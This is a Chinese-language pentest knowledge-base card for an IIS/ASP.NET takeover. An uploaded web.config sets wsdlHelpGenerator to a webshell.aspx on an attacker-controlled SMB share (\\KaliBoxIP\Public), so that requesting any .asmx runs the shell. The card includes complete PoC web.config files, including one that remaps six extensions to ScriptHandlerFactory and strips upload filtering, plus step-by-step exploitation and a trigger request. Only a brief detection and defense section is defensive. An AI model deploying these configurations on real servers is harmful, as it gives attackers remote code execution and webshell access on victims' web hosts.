---
id: web-dotnet-iis-webconfig-wsdlhelpgenerator-asmx-remap-takeover
title: web.config 的 webServices Documentation + wsdlHelpGenerator 指向 SMB webshell.aspx：访问任意 .asmx 即执行，并可把 .ascx/.master/.aspx/.ashx/.svc/.soap 重映射为 ScriptHandlerFactory
type: scenario
domain: web
path: web/dotnet/iis
technique: webconfig-wsdlhelpgenerator-script-handler-remap-takeover
tags:
- iis
- dotnet
- webconfig
- asmx
- wsdlhelpgenerator
- handler-remap
- file-upload
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:35:34+08:00'
  notes: 已对照 content.md 核对：2.2 节 webServices Documentation + wsdlHelpGenerator href=\KaliBoxIP\Public\webshell.aspx 访问 asmx 执行、6 个 ScriptHandlerFactory 重映射(ascx/master/aspx/ashx/svc/soap)与 requestFiltering remove .ascx/.master 的 web.config 与原文一致；SMB 依赖说明一致；未本机复现。
url: /docs/web/dotnet/iis/web-dotnet-iis-webconfig-wsdlhelpgenerator-asmx-remap-takeover/
draft: false
kb_aliases:
- wsdlHelpGenerator webshell
- web.config wsdlHelpGenerator
- WebServices Documentation 接管 asmx
- ScriptHandlerFactory remap
- web.config 重映射 ascx master
- web.config 接管 .NET 文件
---

## 一句话结论

子目录可写 `web.config` 时，在 `<system.web><webServices>` 里加入 `Documentation` 协议并用 `<wsdlHelpGenerator href="\\KaliBoxIP\Public\webshell.aspx"/>` 把 ASMX 的帮助页指向攻击者 SMB 上的 webshell.aspx：访问该目录下任意 `.asmx` 时就会加载并执行它。还可以用 `<handlers>` 把 `.ascx/.master/.aspx/.ashx/.svc/.soap` 重映射到 `System.Web.Script.Services.ScriptHandlerFactory`，让这些更容易上传的扩展也走同类接管。

## 原理

- **wsdlHelpGenerator**：ASP.NET WebServices 在开启 `Documentation` 协议时会输出帮助页，`<wsdlHelpGenerator href="...">` 指定帮助页模板的路径。配成 `\\KaliBoxIP\Public\webshell.aspx` 后，访问同目录的 `.asmx`（或任何走 WebServices 处理器的文件）时 ASP.NET 就从该 UNC 路径加载攻击者页面执行。
- **需要 Documentation 协议**：`<protocols><add name="Documentation"/></protocols>` 才会生成帮助页响应。
- **重映射扩展**：原文用 `System.Web.Script.Services.ScriptHandlerFactory, System.Web.Extensions, Version=4.0.0.0, PublicKeyToken=31bf3856ad364e35` 把 `*.ascx`、`*.master`、`*.aspx`、`*.ashx`、`*.svc`、`*.soap` 全部注册成 Script 处理器（`<handlers>`，`resourceType="File" requireAccess="Script"`），并 `<requestFiltering><fileExtensions>` 移除 `.ascx`、`.master` 限制 —— 这些扩展（尤其 .ascx/.master）比 .aspx/.asmx/.ashx/.svc/.soap 更容易上传，一旦落到被重映射的目录也会被当 ASMX 类文件处理。
- **SMB 依赖**：`wsdlHelpGenerator href` 的文件扩展名很重要（原文：SMB 被阻止时该技术很难用）；无 SMB 时需另找可加载路径。
- 原文把「2.2 接管上传的 .NET 文件」与「2.1.2 接管现有 ASPX」并列为子目录 web.config 代码执行方式。

## 触发条件

- 能把 `web.config` 上传/写入 IIS 子目录或虚拟目录，`webServices` 节与 `handlers` 节未被锁定。
- 目录中存在（或可上传）`.asmx` 等会被 WebServices/ScriptHandlerFactory 处理的文件。
- 目标能访问攻击者 SMB 共享（wsdlHelpGenerator href 为 UNC）；或调成可访问路径。
- 目标 .NET 4.x、System.Web.Extensions 存在。

## 利用步骤

1. 在攻击者 SMB 共享放 `webshell.aspx`（任意 ASP.NET WebShell）。
2. 上传 `web.config` 到目标目录：`<webServices><protocols><add name="Documentation"/></protocols><wsdlHelpGenerator href="\\KaliBoxIP\Public\webshell.aspx"/></webServices>`（要重映射则加 `<handlers>` 的 remap_* 与 requestFiltering 的 remove）。
3. 访问该目录的任意 `.asmx`（或重映射的 .ascx/.master 等）触发加载 webshell。
4. 执行命令/拿 shell。

## PoC

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
    <system.web>
        <webServices>
            <protocols>
                <add name="Documentation"/>
            </protocols>
            <wsdlHelpGenerator href="\\KaliBoxIP\Public\webshell.aspx"/>
        </webServices>
    </system.web>
</configuration>
```

多扩展重映射版本（原文）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
    <system.web>
        <webServices>
            <protocols>
                <add name="Documentation"/>
            </protocols>
            <wsdlHelpGenerator href="\\KaliBoxIP\Public\webshell.aspx"/>
        </webServices>
    </system.web>
    <system.webServer>
        <handlers>
            <add name="remap_asmx1" path="*.ascx" verb="*" type="System.Web.Script.Services.ScriptHandlerFactory, System.Web.Extensions, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" resourceType="File" requireAccess="Script" />
            <add name="remap_asmx2" path="*.master" verb="*" type="System.Web.Script.Services.ScriptHandlerFactory, System.Web.Extensions, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" resourceType="File" requireAccess="Script" />
            <add name="remap_asmx3" path="*.aspx" verb="*" type="System.Web.Script.Services.ScriptHandlerFactory, System.Web.Extensions, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" resourceType="File" requireAccess="Script" />
            <add name="remap_asmx4" path="*.ashx" verb="*" type="System.Web.Script.Services.ScriptHandlerFactory, System.Web.Extensions, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" resourceType="File" requireAccess="Script" />
            <add name="remap_asmx5" path="*.svc" verb="*" type="System.Web.Script.Services.ScriptHandlerFactory, System.Web.Extensions, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" resourceType="File" requireAccess="Script" />
            <add name="remap_asmx6" path="*.soap" verb="*" type="System.Web.Script.Services.ScriptHandlerFactory, System.Web.Extensions, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" resourceType="File" requireAccess="Script" />
        </handlers>
        <security>
            <requestFiltering>
                <fileExtensions>
                    <remove fileExtension=".ascx" />
                    <remove fileExtension=".master" />
                </fileExtensions>
            </requestFiltering>
        </security>
    </system.webServer>
</configuration>
```

```text
GET /<dir>/anything.asmx HTTP/1.1
# 或访问目录中重映射的 .ascx/.master 文件
```

未在本机复现。

## 变体与关联

- 同类 web.config 上传利用：[[web-dotnet-iis-webconfig-handler-self-execution]]、[[web-dotnet-iis-webconfig-compileroptions-resource-out-webshell-filesteal]]、[[web-dotnet-iis-webconfig-aspnetcoremodule-processpath-command]]、[[web-dotnet-iis-webconfig-client-services-json-appservice-deserialization]]、[[web-dotnet-iis-webconfig-stored-xss-mimemap-stateapplication-discovery]]。
- 变体：重映射扩展可换成其它会走 ScriptHandlerFactory 的扩展；`wsdlHelpGenerator` 换成可访问路径。
- 依赖 SMB 通道时：参考本库 SMB 相关卡（[[pentest-initial-access-smb-share-iis-webroot-aspx-upload]]）。

## 检测与防御

- 锁 `webServices`/`handlers` 节，禁止子目录 web.config 覆盖。
- 禁止上传目录可写 web.config；监控 web.config 中 `wsdlHelpGenerator`/`Documentation`/`ScriptHandlerFactory` 的异常配置。
- 监控服务器对 SMB 的外连；限制 `*.ascx/.master` 等文件的上传。
- 对 `.asmx` 目录的异常请求、webshell 行为做检测；应用池最小权限。
